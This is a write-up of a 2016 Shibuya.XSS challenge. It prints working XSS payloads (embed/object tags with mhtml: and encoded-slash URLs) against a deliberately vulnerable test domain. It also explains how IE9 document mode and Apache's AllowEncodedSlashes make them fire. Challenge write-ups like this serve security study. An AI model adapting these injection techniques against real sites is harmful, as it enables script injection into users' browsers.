# Shibuya.XSS JIZEN-GAKUSHU Challenge 2

This challenges was posted by Masato Kinugawa in March 2016, accompanying the Shibuya.XSS event in Tokyo.

## URLs

* http://shibuya.vulnerabledoma.in/jizen2 (Challenge)
* http://shibuyaxss.connpass.com/event/28232/ (Event)
* https://speakerdeck.com/masatokinugawa/shibuya-dot-xss-techtalk-number-7 (Slides)

## Solution

The following solution was submitted by @0x6D6172696F @filedescriptor:

```
<!-- Works on MSIE 11 -->
<meta http-equiv="X-UA-Compatible" content="IE=9">
<object type="text/html" data="mhtml:http://shibuya.vulnerabledoma.in/javascript:alert(1)@if(0)%2f..%2fjizen2?@end#foobar!"></object>
<embed type="text/html" src="mhtml:http://shibuya.vulnerabledoma.in/javascript:alert(1)@if(0)%2f..%2fjizen2?@end#foobar!"></embed>
```

The model solution created by Masato Kinugawa:

http://vulnerabledoma.in/char_test?xss=0&xuac=9&body=%3Cembed%20src=//shibuya.vulnerabledoma.in/javascript:alert%281%29/%252F..%252F..%252Fjizen2%23a%3E

```
<embed src=//shibuya.vulnerabledoma.in/javascript:alert(1)/%2F..%2F..%2Fjizen2#a>
```

## Why does that work?

There is several reasons why this works, and several tricks being used to attack the seemingly secure page:

* The page is being embedded by an external page that itself is using MSIE document mode 9
 * By doing so, not only the embedding page runs in IE9 mode, the embedded one does as well! 
* The page is being loaded via an `embed` element. This will have an interesting effect on MSIE!
 * In this constellation, IE9 mode and embedded by an `embed` or `object`, the property `location.pathname` will *not* be prefixed by a slash! That opens the door for an attack.
* Now, in addition to that, the server configuration of the challenge page allows to use encoded slashes, see the Apache docs about the setting called `AllowEncodedSlashes`: https://httpd.apache.org/docs/2.4/mod/core.html#AllowEncodedSlashes

Combining those tricks, MSIE9 document mode 9, embedding the challenge page to get a `location.pathname` without slash and in addition the abuse or Apache's `AllowEncodedSlahses?? sets all conditions necessary for the alert to pop. 

Challenge solved :)